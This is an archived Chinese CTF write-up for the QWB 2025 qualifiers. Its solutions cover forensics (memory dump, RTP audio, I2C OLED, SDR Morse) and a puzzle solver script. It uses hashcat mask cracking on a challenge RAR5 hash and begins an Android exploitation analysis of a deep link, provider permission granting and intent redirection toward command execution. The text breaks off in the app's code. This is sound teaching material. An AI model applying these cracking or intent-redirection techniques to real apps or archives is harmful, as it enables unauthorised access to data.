---
title: 第九届强网杯 QWB 2025 Quals WriteUp
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2025/12/11/di-jiu-jie-qiang-wang-bei-qwb-2025-quals-writeup
published_at: '2025-12-11'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 第九届强网杯预选赛QWB-2025-Quals(Jeopardy) Person…
license: 版权归原作者所有
content_hash: sha256:0f9197ca8aa65a90a90bc8365e91c232d54b171cea1ddf59dd58486bf7404f10
---

> **原文标题**：第九届强网杯 QWB 2025 Quals WriteUp
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2025/12/11/di-jiu-jie-qiang-wang-bei-qwb-2025-quals-writeup>
> **发布日期**：2025-12-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2025年12月11日2025年12月11日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# 第九届强网杯预选赛QWB-2025-Quals(Jeopardy)

# Personal-Vault

```txt
我的朋友为每个进程创建了一个保险库，可惜我们多年未联系，当我尝试查看他人的秘密时，这个保险库搞垮了我的电脑？请帮帮我！

附件下载 提取码（GAME）
```

直接拿到linux里用strings搜索即可：

```bash
┌──(root㉿kali)-[/home/kali/Desktop/临时项目]
└─# strings -e l  MEMORY.DMP | grep "flag{"
flag{personal_vault
flag{personal_
flag{personal_vault_seems_a_little_volatile_innit}
flag{personal_vault_seems_a_little_volatile_innit}
flag{personal
```

![image-20251115104127038](./images/02.webp)

所以flag就是：

```txt
flag{personal_vault_seems_a_little_volatile_innit}
```

# The_Interrogation_Room

```
题目内容：
Reminder:
- Complete all rounds to get the flag (or a gift).
- Any invalid token terminates the session.
- Spaces must be added on both sides of '(' and ')'.
```

很多WP的脚本都是AI的产物。。所以基本上只能贴上一个AI再次写的脚本了。。。。#

```python
#!/usr/bin/env python3
import socket
import hashlib
import re
import sys

# 默认本地 在本地复现
HOST = "127.0.0.1"
PORT = 9999

if len(sys.argv) >= 2:
    HOST = sys.argv[1]
if len(sys.argv) >= 3:
    PORT = int(sys.argv[2])

# 用于爆破 XXXX
CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

#===============================================================
# (1) 纠错码定义：8 信息位 + 9 校验位 = 17 问题
#===============================================================
# 每一列是一个奇偶组合（对应一个问题）
COLS = [
    [0, 3, 5, 6],
    [6],
    [2, 3, 4, 5, 6],
    [0, 3, 4, 6, 7],
    [0, 2, 3, 4, 6, 7],
    [1, 4, 5, 6, 7],
    [0, 1, 2, 3],
    [3, 4, 7],
    [2, 4, 6, 7],
    [2, 3, 4, 5, 7],
    [0, 3, 5, 6, 7],
    [2, 3, 4, 6],
    [0, 2, 3, 5, 6],
    [2, 5],
    [1, 2, 3, 5],
    [0, 1, 3, 7],
    [1, 2, 3, 4, 6],
]

#===============================================================
# Socket I/O
#===============================================================
def recvuntil(sock, end=b"\n"):
    data = b""
    while not data.endswith(end):
        ch = sock.recv(1)
        if not ch:
            break
        data += ch
    return data.decode(errors="ignore")

def sendline(sock, s):
    if isinstance(s, str):
        s = s.encode()
    if not s.endswith(b"\n"):
        s += b"\n"
    sock.sendall(s)

#===============================================================
# POW 求解
#===============================================================
def solve_pow(suffix, target_hash):
    suf = suffix.encode()
    print(f"[*] Solving PoW: sha256(XXXX+{suffix}) == {target_hash}")

    for a in CHARS:
        for b in CHARS:
            for c in CHARS:
                for d in CHARS:
                    pre = (a + b + c + d).encode()
                    if hashlib.sha256(pre + suf).hexdigest() == target_hash:
                        print("[+] POW solved:", pre.decode())
                        return pre.decode()

    raise RuntimeError("POW 不可能失败，这说明题目损坏。")

#===============================================================
# Encoding / Decoding
#===============================================================
def encode_secret_bits(bits):
    codeword = []
    for col in COLS:
        v = 0
        for idx in col:
            v ^= bits[idx]
        codeword.append(v)
    return codeword

def decode_from_answers(ans):
    candidates = []
    for m in range(256):
        S = [(m >> i) & 1 for i in range(8)]
        cw = encode_secret_bits(S)
        dist = sum(cw[i] != ans[i] for i in range(17))
        if dist == 2:  # 囚犯撒谎恰好两次
            candidates.append(S)

    if len(candidates) == 1:
        return candidates[0]

    # fallback：找最小汉明距离
    bestD = 999
    bestS = None
    for m in range(256):
        S = [(m >> i) & 1 for i in range(8)]
        cw = encode_secret_bits(S)
        d = sum(cw[i] != ans[i] for i in range(17))
        if d < bestD:
            bestD = d
            bestS = S
    return bestS

#===============================================================
# XOR 表达式生成（白名单限制）
#===============================================================
def xor_two(a, b):
    # (a XOR b) = (a AND b==0) OR (a==0 AND b)
    return f"( ( {a} and ( {b} == 0 ) ) or ( ( {a} == 0 ) and {b} ) )"

def xor_many(vars_expr):
    if len(vars_expr) == 1:
        return vars_expr[0]
    e = xor_two(vars_expr[0], vars_expr[1])
    for v in vars_expr[2:]:
        e = xor_two(e, v)
    return e

def build_expr(col):
    vs = [f"S{i}" for i in col]
    expr = xor_many(vs)
    return f"{expr} == 1"

#===============================================================
#  主程序
#===============================================================
def main():
    s = socket.socket()
    s.connect((HOST, PORT))

    print(f"[*] Connected to {HOST}:{PORT}")

    #---- POW ----
    line = recvuntil(s)
    print(line, end="")

    m = re.search(r"sha256\(XXXX\+([A-Za-z0-9]+)\) == ([0-9a-f]+)", line)
    if not m:
        raise RuntimeError("无法解析 POW 提示：", line)

    suffix = m.group(1)
    target_hash = m.group(2)

    recvuntil(s)  # Give me XXXX:
    xxxx = solve_pow(suffix, target_hash)
    sendline(s, xxxx)

    # 读 Notice
    print(recvuntil(s), end="")

    #===========================================================
    #   25 轮审讯
    #===========================================================
    for rnd in range(25):
        print(f"\n========== Round {rnd+1} ==========")

        answers = []

        # 17 个问题
        for i in range(17):
            # 等待提示
            while True:
                line = recvuntil(s)
                print(line, end="")
                if "Ask your question" in line:
                    break

            expr = build_expr(COLS[i])
            sendline(s, expr)
            print("[>] Q:", expr)

            # 收答案
            while True:
                line = recvuntil(s)
                print(line, end="")
                if "Prisoner's response" in line:
                    if "True" in line:
                        answers.append(1)
                    else:
                        answers.append(0)
                    break

        # 等待 reveal secrets
        while True:
            line = recvuntil(s)
            print(line, end="")
            if "Now reveal the true secrets" in line:
                break

        # 解码出真实 S0..S7
        S = decode_from_answers(answers)
        print("[*] Decoded secrets:", S)

        sendline(s, " ".join(str(x) for x in S))

        # 读取结果
        while True:
            line = recvuntil(s)
            if not line:
                return
            print(line, end="")
            if "ask your next round" in line.lower():
                break
            if "laughs triumphantly" in line.lower():
                print("[-] Failed. Wrong secrets.")
                return
            if "flag" in line.lower():
                return

if __name__ == "__main__":
    main()
```

# 谍影重重 6.0:

```
题目内容：
经过我国执法部门的努力，终于在今年十月提取出了张纪星(系杜撰名字,与现实人员无关)被捕前布置的监听设备中的加密信息，据本人供述其曾恢复过我国一份绝密情报。

flag为情报所提及的详细时间和地址的md5值，即flag{md5(x年x月x日x时x分于x地)}。

[附件下载](<https://ichunqiu-fujian.oss-cn-beijing.aliyuncs.com/ba5ab86a661f0c8904d5bd2d6732cbd4/%E8%B0%8D%E5%BD%B1%E9%87%8D%E9%87%8D6.0_0e603d136d7edd20ad6008a0c5d03eab.7z>)

题目提示：本题依托于架空的时间线，取材自真实历史事件，请关注地点信息。
```

追踪UDP流，发现是RPT数据，根据题目描述监听设备中的加密信息，可知是音频数据：

![image-20251126205439775](./images/03.webp)

搜索从pcap中提取wav:

![image-20251126210006636](./images/04.webp)

[从pcap文件提取转wav语音文件 | 洞香春](https://wdd.js.org/posts/2020/05/fosfbg/)

```bash
rtpbreak -r Data.pcap -g -m -d ./
```

会得到一大堆pacp,wav,txt文件。

利用脚本都转化为wav，并且自动增幅一些，不然声音太小了,用大佬的脚本转化一下：

```python
import os
import subprocess
import re

# 获取当前目录下所有文件
files = os.listdir(".")

# 匹配形如 rtp.0.X.raw 的文件
pattern = re.compile(r"rtp\.0\.(\d+)\.raw")

for file in files:
    match = pattern.match(file)
    ifmatch:
        num = match.group(1)
        output_wav = f"{num}.wav"
        print(f"[*] 正在转换并自动增幅：{file} -> {output_wav}")

        try:
            # 使用 sox 自动归一化增幅 (-n)
            subprocess.run([
                "sox", "-r8000", "-c1", "-t", "ul", file,
                "-t", "wav", output_wav,
                "gain", "-n"
            ], check=True)
        except subprocess.CalledProcessError as e:
            print(f"[!] 处理失败：{file}，错误：{e}")

print("[✅] 所有文件已转换并自动增幅完成！")
```

用语言转文字：

```bash
import whisper
import os
import warnings

# 忽略警告
warnings.filterwarnings("ignore")

# ✅ 设置 1: 文件夹路径 (直接用当前目录，不需要改)
folder = "."
output_file = "result.txt"

# ✅ 设置 2: 模型 (medium 对中文识别更好)
print("[+] 正在加载 Whisper 模型 (medium)...")
try:
    # 如果报错内存不足，请把 "medium" 改回 "base"
    model = whisper.load_model("base")
except Exception as e:
    print(f"[!] 模型加载失败: {e}")
    print("请确保你已经安装了 pip install openai-whisper")
    exit()

print(f"[+] 开始处理文件夹: {os.getcwd()}")
print("[+] 结果将保存到: " + output_file)

# 打开文件准备写入
with open(output_file, "w", encoding="utf-8") as f:
    # ✅ 自动扫描所有 wav 文件 (比 range 循环更稳定)
    files = [file for file in os.listdir(folder) if file.endswith(".wav")]

    # 按数字排序 (确保 1.wav, 2.wav 顺序正确)
    files.sort(key=lambda x: int(os.path.splitext(x)[0]) if x.split('.')[0].isdigit() else x)

    total = len(files)

    for i, filename in enumerate(files, 1):
        filepath = os.path.join(folder, filename)

        try:
            print(f"[{i}/{total}] 正在识别: {filename} ...")

            # ✅ 核心识别代码
            result = model.transcribe(
                filepath,
                language="zh",  # 强制中文
                fp16=False,  # 防止CPU报错
                initial_prompt="以下是简体中文的线索录音。"  # 强制简体
            )

            text = result["text"].strip()

            # 输出并保存
            print(f"    -> {text}")
            f.write(f"{filename}: {text}\n")
            f.flush()  # 实时保存

        except Exception as e:
            print(f"[!] {filename} 失败: {e}")
            f.write(f"{filename}: [识别失败]\n")

print(f"\n✅ 全部完成！请查看 {output_file}")
```

理论来说，输出结果会出现(参考[2025-强网杯-WriteUp By N0wayBack](https://mp.weixin.qq.com/s/oHrFdG0vvHKNlWguUWVXAA))：

![](./images/05.webp)

得到数组：

```bash
651 466 3145 1427 1616 6142 1466 0701 4566 6160 1411 4514 2607 1146 6660 1421 4371 6565 1421 4470
```

按照大佬说的，这些数据里面没有出现8,大概率是8进制。也就是说这串字符很可能是八进制串，我们重新二二三三分类一下

```bash
65 146 63 145 142 71 61 66 142 146 60 70 145 66 61 60 141 145 142 60 71 146 66 60 142 143 71 65 65 142 144 70
```

拿到随波逐流里面看看：

![image-20251126212409150](./images/06.webp)

看到8进制转字符出现：

```bash
5f3eb916bf08e610aeb09f60bc955bd8
```

拿去解压压缩包，成成功：

![image-20251126212528521](./images/07.webp)

txt文件的内容是：

```bash
我已截获破译敌特分子情报内容，请后方分析其传递的具体时间。
```

录音的内容是：

```bash
表兄近日可好？上回托您带的廿四蛋秋茶，家母煮夫务必已在辰时正过三刻前送到，切忌用金丝紧和装拓此处潮器重，莫让干货受了霉。若干的及时可感的菊花开前便可让铺子开张。一切安好，我快按照要求准备好抽查，我该送到河底。送至双鲤湖西岸南山茶铺放右边第二个橱柜，莫放错。我已知悉你在哪边好玩，安好。一切安好，希望你我二人早日相见。指日好歹。茶叶送到了，但是满了10日茶铺，看来只能令陈神一料。梅州拿宾亲马某种。
```

最后可以让AI分析：

![image-20251126213713921](./images/08.webp)

flag:

**flag{2a97dec80254cdb5c526376d0c683bdd}**

后面的题目要告一段落了，正在学习web…

ok，我回来了，想我没？

# legacyOLED

```bash
题目内容：
这么古老的玩意，怎么还有这么多人用？
```

用pulseview打开sr文件，选择i2s解码器，D0接SCL，D1接SDA

![image-20251203140656636](./images/09.webp)

正确解码是,这个sr文件模拟了单片机发送数据给OLED屏幕的数据，所有数据会被解码然后显示在oled屏幕上，所以我们接下来就是要提取发送给oled的数据，然后用脚本将数据模拟出来（模拟实际oled上显示的内容）。用官方的程序提取完整数据：

工具是sigrok-cli

CMD输入命令（省略了很多基础步骤）:

```powershell
.\sigrok-cli.exe -i legacyOLED.sr -P i2c:sda=D0:scl=D1 > i2c_dump.txt
```

然后拿下面的脚本去模拟oled上的内容:

```python
import re
import os
import numpy as np
from PIL import Image

# ================= 配置 =================
filename = 'i2c_dump.txt'
output_dir = 'final_frames'
WIDTH = 128
HEIGHT = 64
os.makedirs(output_dir, exist_ok=True)

# =======================================

def parse_txt_to_transactions(file_path):
    """
    将文本 dump 解析为 I2C 事务列表。
    格式参考: i2c-1: Start, i2c-1: Address write: 3C, i2c-1: Data write: 00 ...
    """
    print(f"[*] 正在解析文本数据: {file_path} ...")

    transactions = []
    current_packet = []
    in_packet = False

    # 兼容多种编码读取
    content = ""
    for enc in ['utf-16', 'utf-8', 'latin-1']:
        try:
            with open(file_path, 'r', encoding=enc) as f:
                content = f.read()
            break
        except:
            continue

    # 按行处理
    lines = content.splitlines()
    for line in lines:
        line = line.strip()

        # 检测 Start
        if "Start" in line:
            if current_packet:  # 如果上一个包没正常结束，先存起来
                transactions.append(current_packet)
            current_packet = []
            in_packet = True

        # 检测 Stop
        elif "Stop" in line:
            if current_packet:
                transactions.append(current_packet)
            current_packet = []
            in_packet = False

        # 检测 Address Write
        elif "Address write:" in line:
            match = re.search(r'Address write:\s*([0-9a-fA-F]+)', line)
            if match:
                addr = int(match.group(1), 16)
                # 我们把地址作为包的第0个元素
                current_packet.append(addr)

        # 检测 Data Write
        elif "Data write:" in line:
            match = re.search(r'Data write:\s*([0-9a-fA-F]+)', line)
            if match:
                val = int(match.group(1), 16)
                current_packet.append(val)

    # 最后一个包
    if current_packet:
        transactions.append(current_packet)

    print(f"[*] 解析出 {len(transactions)} 个 I2C 数据包")
    return transactions

def reconstruct_ssd1306(transactions):
    """
    模拟 SSD1306 控制器行为 (移植自那个高阶脚本)
    """
    print("[*] 开始模拟 SSD1306 控制器...")

    # SSD1306 内部状态
    addr_mode = 0  # 0: Horizontal, 1: Vertical, 2: Page (默认是Page, 但有些驱动初始化为0)
    col_start, col_end = 0, WIDTH - 1
    page_start, page_end = 0, (HEIGHT // 8) - 1
    cur_col = 0
    cur_page = 0

    # 显存 (FrameBuffer)
    fb = np.zeros((HEIGHT, WIDTH), dtype=np.uint8)

    frame_idx = 0

    for tx in transactions:
        if len(tx) < 2:
            continue

        # I2C地址通常是 0x3C (写) -> 0x78 >> 1
        # 但有些解析出来是 0x3C，有些是 0x78，只要有数据就行，不严格校验地址

        # 控制字节 (Co, D/C#)
        # 0x00: 命令流
        # 0x40: 数据流
        # 0x80: 单个命令
        # 0xC0: 单个数据

        # 在 sigrok dump 中，tx[0] 是地址，tx[1] 是第一个数据字节(通常是控制字)
        ctrl_byte = tx[1]
        data_bytes = tx[2:]

        # === 命令模式 ===
        if ctrl_byte == 0x00 or ctrl_byte == 0x80:
            i = 0
            while i < len(data_bytes):
                cmd = data_bytes[i]
                i += 1

                # 0x20: Set Memory Addressing Mode
                if cmd == 0x20 and i < len(data_bytes):
                    addr_mode = data_bytes[i] & 0x03
                    i += 1
                    # print(f"DEBUG: Set Addr Mode to {addr_mode}")

                # 0x21: Set Column Address
                elif cmd == 0x21 and i + 1 < len(data_bytes):
                    col_start = data_bytes[i]
                    col_end = data_bytes[i + 1]
                    cur_col = col_start  # 重置光标
                    i += 2

                # 0x22: Set Page Address
                elif cmd == 0x22 and i + 1 < len(data_bytes):
                    page_start = data_bytes[i]
                    page_end = data_bytes[i + 1]
                    cur_page = page_start  # 重置光标
                    i += 2

                # 简单的光标跳转 (低4位/高4位列地址)
                elif 0x00 <= cmd <= 0x0F:  # Set Lower Column Start Address
                    # 这里简化处理，只做简单的提醒，完整模拟太复杂
                    pass
                elif 0x10 <= cmd <= 0x1F:  # Set Higher Column Start Address
                    pass
                elif 0xB0 <= cmd <= 0xB7:  # Set Page Start Address
                    cur_page = cmd & 0x0F

        # === 数据模式 ===
        elif ctrl_byte == 0x40 or ctrl_byte == 0xC0:
            for byte in data_bytes:
                # 只有在有效范围内才写入
                if (0 <= cur_col <= col_end) and (0 <= cur_page <= page_end):
                    for bit in range(8):
                        # 映射到像素坐标
                        pixel = (byte >> bit) & 1
                        y = cur_page * 8 + bit
                        x = cur_col

                        if y < HEIGHT and x < WIDTH:
                            fb[y, x] = 255 if pixel else 0

                # === 核心逻辑：光标移动 ===
                # 这就是为什么直接画会乱，必须根据 mode 走

                # Mode 0: Horizontal (水平模式) -> 画完一行，跳下一行
                if addr_mode == 0:
                    cur_col += 1
                    if cur_col > col_end:
                        cur_col = col_start
                        cur_page += 1
                        if cur_page > page_end:
                            cur_page = page_start
                            # !!! 一帧结束，保存图片 !!!
                            save_frame(fb, frame_idx)
                            frame_idx += 1

                # Mode 1: Vertical (垂直模式) -> 画完一列，跳下一列
                # (你之前全是条纹很可能就是因为这个模式)
                elif addr_mode == 1:
                    cur_page += 1
                    if cur_page > page_end:
                        cur_page = page_start
                        cur_col += 1
                        if cur_col > col_end:
                            cur_col = col_start
                            # !!! 一帧结束，保存图片 !!!
                            save_frame(fb, frame_idx)
                            frame_idx += 1

                # Mode 2: Page (页模式) -> 类似水平，但不会自动换页
                elif addr_mode == 2:
                    cur_col += 1
                    if cur_col > col_end:
                        cur_col = col_start
                        # Page 模式通常需要手动发指令换页，这里简单处理

    # 最后如果还有内容，保存一下
    save_frame(fb, frame_idx)

def save_frame(fb, idx):
    # 只有当画面不是全黑时才保存(可选)
    if np.sum(fb) > 0:
        img = Image.fromarray(fb)
        # img = img.convert('1') # 转二值
        path = f"{output_dir}/frame_{idx:04d}.png"
        img.save(path)
        if idx % 10 == 0:
            print(f"    Saved {path}")

if __name__ == '__main__':
    txs = parse_txt_to_transactions(filename)
    if txs:
        reconstruct_ssd1306(txs)
        print(f"\n[+] 处理完成！请查看文件夹: {output_dir}")
```

![image-20251203142350382](./images/10.webp)

选择这一张完整的图片，接下来的内容就是图片隐写。

```bash
java -jar stegsolve.jar
```

![3](./images/11.webp)

工具是Stegslove,按照图片所示选择参数即可。

```bash
436f6e6772617475 6c6174696f6e7320  Congratu lations
6f6e20796f757220 696e637265646962  on your  incredib
6c65207375636365 7373212020a8d0ca  le succe ss!  ...
20666c6167206973 207177627b526534   flag is  qwb{Re4
315f4d6135746537 2d4f352d5335446c  1_Ma5te7 -O5-S5Dl
336f365f3132437d 212020596f752062  3o6_12C} !  You b
7265207265616c6c 7920736d61727422  re reall y smart"
```

# BlackPearl

询问AI，利用工具查看，得知是无线电的记录的信息。聊天记录：

```bash
文件名 1200000_fc.raw：
.raw：通常代表 IQ 数据（I/Q Data），这是 SDR 设备（如 RTL-SDR, HackRF）录制的原始无线电信号数据。
1200000：这通常代表 采样率 (Sample Rate)，即 1.2 Msps (1,200,000 samples per second)。这是 RTL-SDR 常见的采样率。
fc：通常代表 中心频率 (Frequency Center)。虽然文件名没写具体频率是多少，但解题通常只需要采样率就能还原出信号的相对波形。
文件大小 3.5GB：这非常大，说明录制了很长一段时间，或者数据精度很高（比如 float32）。
题目描述暗示：
"Captain Jack Sparrow" (杰克船长) & "Black Pearl" (黑珍珠号)：海盗、船。
"Strange signal" (奇怪的信号)：这是一道信号题。
"Horizon" (地平线)：这通常是 CTF 里的一个“黑话”或强暗示，指向 SSTV (慢扫描电视)。因为 SSTV 常用于从国际空间站（ISS）或卫星传输“从太空看地平线”的图像。此外，海盗船在海上通过无线电（AIS 或 摩尔斯）通信也是一种思路
```

用gnuradio来raw转wav（这里的思路是查看别人的WP得到的参考）：

按照如图来参考设置即可，具体细节：

Varlable的value要改为1200000,Flie Source的数据类型改为float。

![image-20251203224533043](./images/12.webp)

然后得到输出的wav音频，拖入audacity，查看频谱图：

![image-20251203224938217](./images/13.webp)

![image-20251203225004357](./images/14.webp)

之后往后拉，发现柱状，其实就是莫斯密码：

![image-20251203225044886](./images/15.webp)

就是摩斯密码，断断续续的，短的代表.，长的代表_，别人的WP都是手敲`._`，我一直在寻找脚本，但是无果，目前只能贴上别人WP提取的摩斯密码原文：

```bash
-.- .--- --.- -..- . .. .. ..--- .- ....- .- --.- .- -- ....- ... .-- -..- ... --.- ..- .- .. ..-. .- -.-- .- .- -.- .- .. -... --.- -.-. .- .- -... .... ..-. -.- . ....- ... ..-. -.- .- --.- -.. .... ... -.-- .- .- -... ..-. -.- .- .- --.- .- -.-. -- -..- .-- -.. ..--- .- .- --. .- .- .. -- --.. .-- --. -.-. --.. --.. --- --- .-. ....- .... .. -- .- -... .- .- -... --.- --... ...-- -..- ..- -.-. .--- --. -.- -..- --.. --.- .-. --. -.-. -... ...- --. --... .... --.- ..-. --- .-. .-- ....- .-- --. -.... -.. -..- -.- .- -.. -.-. -.- .-- ..-. .-. -- .-. ....- --- .. ...- .-. .... . -. ....- .... --.- -... -.- .--. --. -.. .-. . .--- .. -.-- . -... . --.- .--- ... -.-. .-.. --. -..- --.- ..- .- -.-- -.-. --.. -... .-- --- .--- ..... -... -.... ..-. .-.. --- .- -.-. -- .-- .--- --.. --... --... ...- ..-. ..-. ...-- .-- .-. .--- . ...-- .-- -..- ... -- .-.. . -..- .--- .- ..- -.-- --... -.... .-.. .... --.. -.-. .-- -.... .--- .--. -- --- --... -.... -.-. --. .... -.... -... .... . -... ... .--- -... .... --- ..... --. .- .... .... -. -... --. .. ..--- .- ....- --... -. -. -..- .-. --.- ..-. --.. ...-- ..--- .- --.- --- -..- --- ...- ... .-. .- -- -.-. --.- .. .- .-
```

拿到赛博厨师里面解密：

```bash
KJQXEII2A4AQAM4SWXSQUAIFAYAAKAIBQCAABHFKE4SFKAQDHSYAABFKAAQACMXWD2AAGAAIMZWGCZZOOR4HIMABAABQ73XUCJGKXZQRGCBVG7HQFORW4WG6DXKADCKWFRMR4OIVRHEN4HQBKPGDREJIYEBEQJSCLGXQUAYCZBWOJ5B6FLOACMWJZ77VFF3WRJE3WXSMLEXJAUY76LHZCW6JPMO76CGH6BHEBSJBHO5GAHHNBGI2A47NNXRQFZ32AQOXOVSRAMCQIA
```

询问AI得知是base32密文，解密一下是一个压缩包，有密码：

![image-20251204113613781](./images/16.webp)

在音谱里面，往后拉：

![dsa](./images/17.webp)

细调就能看到神秘数字：

![](./images/18.webp)

可以看到大概：1d3 c8 cy582dd，有些地方看不太清打上掩码爆破一下1d3c8c??82d?

不知为何，我无法使用APCHR工具，尝试hashcat:

```bash
rar2john download.rar >hashrar.txt
```

hash是`$rar5$16$eef4124cabe6113083537cf02ba36e58$15$de1dd40189562c591e391589c8de1e01$8$53cc389128c10248`

```bash
hashcat -m 13000 hashrar.txt -a 3 1d3c8c?a?a82d?a --force
#-m 13000是rar5的模式
```

![image-20251204150150590](./images/19.webp)

密码就是:

```bash
1d3c8c7582dd
1d3c8c7582dd
```

解压得到flag：`flag{fa61cde1c174b-79a8-5cb9-3ea464e3dbca}`

# Qcalc

```bash
题目内容：
Is it really just a normal calc?, i dont know...

Notes: This is an Android Exploitation challenge that requires you to create an exploit application (.apk). Once you have created a working exploit, please submit it to POC Tester below. It is recommended that you verify the exploit works locally before submitting.

Flag location /data/data/com.qinquang.calc/flag-xxxxxxxx.txt

http://qwb2025.0e7.cn:5000/
http://qwb2025.0e7.cn:5001/
http://qwb2025.0e7.cn:5002/
http://qwb2025.0e7.cn:5003/
http://qwb2025.0e7.cn:5004/
```

附件是一个apk文件，是一道安卓逆向题。

似乎被AI说的很简单，但其实不然。

贴出安卓逆向一般流程（来自看雪论坛，参考大佬的文章[Brinmon](https://bbs.kanxue.com/user-home-970470.htm)）：

![](https://bbs.kanxue.com/upload/attach/202503/970470_E9JZA5Q2R67VQJ6.png)

贴出AndroidMainActivities.xml:

```java
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" android:versionCode="1" android:versionName="1.0" android:compileSdkVersion="36" android:compileSdkVersionCodename="16" package="com.qinquang.calc" platformBuildVersionCode="36" platformBuildVersionName="16">
    <uses-sdk android:minSdkVersion="24" android:targetSdkVersion="35"/>
    <permission android:name="com.qinquang.calc.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION" android:protectionLevel="signature"/>
    <uses-permission android:name="com.qinquang.calc.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION"/>
    <application android:theme="@style/Theme.VulnCalc" android:label="@string/app_name" android:icon="@mipmap/ic_launcher" android:debuggable="true" android:allowBackup="true" android:supportsRtl="true" android:extractNativeLibs="false" android:fullBackupContent="@xml/backup_rules" android:roundIcon="@mipmap/ic_launcher_round" android:appComponentFactory="androidx.core.app.CoreComponentFactory" android:dataExtractionRules="@xml/data_extraction_rules">
        <activity android:name="com.qinquang.calc.MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
            <intent-filter>
                <action android:name="android.intent.action.VIEW"/>
                <category android:name="android.intent.category.DEFAULT"/>
                <category android:name="android.intent.category.BROWSABLE"/>
                <data android:scheme="qiangcalc" android:host="calculate"/>
            </intent-filter>
        </activity>
        <activity android:name="com.qinquang.calc.HistoryActivity" android:exported="false"/>
        <activity android:theme="@android:style/Theme.Translucent.NoTitleBar" android:name="com.qinquang.calc.BridgeActivity" android:exported="false"/>
        <activity android:theme="@android:style/Theme.NoDisplay" android:name="com.qinquang.calc.PingActivity" android:exported="false"/>
        <provider android:name="com.qinquang.calc.HistoryProvider" android:exported="false" android:authorities="com.qinquang.calc" android:grantUriPermissions="true"/>
        <provider android:name="androidx.startup.InitializationProvider" android:exported="false" android:authorities="com.qinquang.calc.androidx-startup">
            <meta-data android:name="androidx.emoji2.text.EmojiCompatInitializer" android:value="androidx.startup"/>
            <meta-data android:name="androidx.lifecycle.ProcessLifecycleInitializer" android:value="androidx.startup"/>
            <meta-data android:name="androidx.profileinstaller.ProfileInstallerInitializer" android:value="androidx.startup"/>
        </provider>
        <receiver android:name="androidx.profileinstaller.ProfileInstallReceiver" android:permission="android.permission.DUMP" android:enabled="true" android:exported="true" android:directBootAware="false">
            <intent-filter>
                <action android:name="androidx.profileinstaller.action.INSTALL_PROFILE"/>
            </intent-filter>
            <intent-filter>
                <action android:name="androidx.profileinstaller.action.SKIP_FILE"/>
            </intent-filter>
            <intent-filter>
                <action android:name="androidx.profileinstaller.action.SAVE_PROFILE"/>
            </intent-filter>
            <intent-filter>
                <action android:name="androidx.profileinstaller.action.BENCHMARK_OPERATION"/>
            </intent-filter>
        </receiver>
    </application>
</manifest>
```

关键信息：

1. Deep Link 入口:

`xml
<activity android:name="com.qinquang.calc.MainActivity" android:exported="true">
<intent-filter>
<action android:name="android.intent.action.VIEW"/>
<category android:name="android.intent.category.DEFAULT"/>
<category android:name="android.intent.category.BROWSABLE"/>
<data android:scheme="qiangcalc" android:host="calculate"/>
</intent-filter>
</activity>`

- **有效信息**：MainActivity 是对外开放的 (exported=”true”)，而且它配置了一个 **Deep Link (深度链接)**。
- 这意味着我们可以通过构造一个特殊的 URL 来从外部直接启动这个 App，并向它传递数据。
- **攻击载荷构造**：
  - scheme: qiangcalc
  - host: calculate
  - **结论**：我们的攻击入口 URL 格式必须是 qiangcalc://calculate?参数=…。任何攻击代码（Payload）都必须塞在这个链接里发过去。

2. 找到宝藏：可被授权的 Provider

   请看这段代码：

`xml
<provider android:name="com.qinquang.calc.HistoryProvider"
android:exported="false"
android:authorities="com.qinquang.calc"
android:grantUriPermissions="true"/>`

- **有效信息**：
  1. exported=”false”：正常情况下，你的攻击 App **不能**直接读取它的数据（比如直接 query content://com.qinquang.calc 会报错）。
  2. android:grantUriPermissions=”true”：**这是致命弱点！** 这意味着，虽然它是私有的，但如果 App 内部有某个组件（比如 BridgeActivity）愿意把权限“借”给别人，系统是允许的。
- 这就是我们为什么要搞 Intent 重定向的原因。我们需要骗 App 内部的人（BridgeActivity）把这个 Provider 的大门钥匙（权限）扔给我们。

3. 确认隐藏关卡：私有 Activity

`xml
<activity android:theme="@android:style/Theme.Translucent.NoTitleBar"
android:name="com.qinquang.calc.BridgeActivity"
android:exported="false"/>
<activity android:theme="@android:style/Theme.NoDisplay"
android:name="com.qinquang.calc.PingActivity"
android:exported="false"/>`

- **有效信息**：
  - BridgeActivity：它是私有的，我们不能直接启动它。必须通过 MainActivity 中转。
  - PingActivity：名字里带 “Ping”，通常意味着会有执行系统命令（ping）的功能，这很可能就是我们要利用的 **RCE (远程代码执行) 点**。
  - Theme.NoDisplay：说明它是一个后台执行的 Activity，看不到界面，适合偷偷干坏事。

4. 意外惊喜：调试权限

```xml
<application ... android:debuggable="true" ...>
```

- **有效信息**：android:debuggable=”true”。
- **黑客视角**：在实战/CTF中这简直是天赐良机。这意味着如果我们在模拟器或真机上安装了这个 App，我们可以使用 adb shell run-as com.qinquang.calc **直接切换到这个 App 的用户身份**。
- **用途**：你可以直接进到它的私有目录 /data/data/com.qinquang.calc/ 去看 history.yml 到底长什么样，或者 Flag 文件到底叫什么名字

双击`com.qinquang.calc.MainActivity`进入主入口，贴出代码：

```java
package com.qinquang.calc;

import android.content.ContentValues;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.view.View;
import android.widget.Button;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;
import androidx.constraintlayout.core.motion.utils.TypedValues;

/* loaded from: classes3.dex */
public class MainActivity extends AppCompatActivity {
    private HistoryManager historyManager;
    private TextView tvInput;
    private String input = "";
    private String operator = "";
    private double firstNum = 0.0d;

    /* JADX INFO: Access modifiers changed from: protected */
